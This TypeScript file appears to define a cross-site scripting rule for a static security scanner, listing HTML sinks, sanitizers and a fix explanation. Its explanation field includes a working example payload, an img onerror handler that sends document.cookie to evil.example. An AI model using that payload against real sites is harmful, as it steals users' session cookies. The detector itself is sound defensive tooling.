import ts from "typescript";
import { unwrap } from "../project/origin.ts";
import type { Rule, SinkContext, SinkSpec } from "./types.ts";

const base = { cwe: 79, severity: "high" } as const;
const REQUEST_OBJECT = /^\w+\.(?:body|query|params|headers|cookies)$/;
const HTML_TYPE = /html/i;

/** A string that the browser will read as a page: not an object, and not declared as something else. */
const sendsHtml = ({ node, value, origins }: SinkContext) => {
  const sent = unwrap(value);
  if (ts.isObjectLiteralExpression(sent) || ts.isArrayLiteralExpression(sent)) return false;
  if (REQUEST_OBJECT.test(sent.getText())) return false;
  const resolved = origins.resolveValue(sent);
  if (
    resolved?.kind === "node" &&
    (ts.isObjectLiteralExpression(resolved.node) || ts.isArrayLiteralExpression(resolved.node))
  )
    return false;
  // res.type("text/plain").send(...) and res.set("Content-Type", ...)
  for (
    let call: ts.Node = node;
    ts.isCallExpression(call) && ts.isPropertyAccessExpression(call.expression);
  ) {
    const inner: ts.Expression = call.expression.expression;
    if (ts.isCallExpression(inner) && ts.isPropertyAccessExpression(inner.expression)) {
      const method = inner.expression.name.text;
      const declared = inner.arguments.at(-1);
      if (
        /^(?:type|contentType|set|header)$/.test(method) &&
        declared &&
        ts.isStringLiteralLike(declared) &&
        declared.text.includes("/") &&
        !HTML_TYPE.test(declared.text)
      )
        return false;
    }
    call = inner;
  }
  return true;
};

const sinks: SinkSpec[] = [
  { ...base, kind: "property-write", property: "innerHTML" },
  { ...base, kind: "property-write", property: "outerHTML" },
  { ...base, kind: "call", callee: "*.insertAdjacentHTML", args: [1] },
  { ...base, kind: "call", callee: "global:document.write", args: [0] },
  { ...base, kind: "call", callee: "global:document.writeln", args: [0] },
  { ...base, kind: "jsx-attribute", attribute: "dangerouslySetInnerHTML" },
  ...["Html", "Script", "Style", "Url", "ResourceUrl"].map(
    (kind): SinkSpec => ({ ...base, kind: "call", callee: `*.bypassSecurityTrust${kind}`, args: [0] }),
  ),
  { ...base, kind: "call", callee: "express:response.send", args: [0], when: sendsHtml },
];

export const xss: Rule = {
  id: "xss",
  title: "Cross-Site Scripting (XSS)",
  owasp: "A05:2025 Injection",
  detect: {
    kind: "taint",
    sinks,
    sanitizers: [
      "dompurify:sanitize",
      "isomorphic-dompurify:sanitize",
      "escape-html:default",
      "he:encode",
      "lodash:escape",
      "validator:escape",
    ],
  },
  explain: {
    why: "Input is placed into the page as markup, so a browser runs any script inside it with the victim's session.",
    attack:
      "A link carrying <img src=x onerror=fetch('//evil.example/?c='+document.cookie)> steals the cookies of whoever opens it.",
    fix: "Insert text as text (textContent, or normal framework binding). When HTML is required, clean it with DOMPurify or escape it for the server response.",
    secureExample: "element.textContent = name;",
  },
};
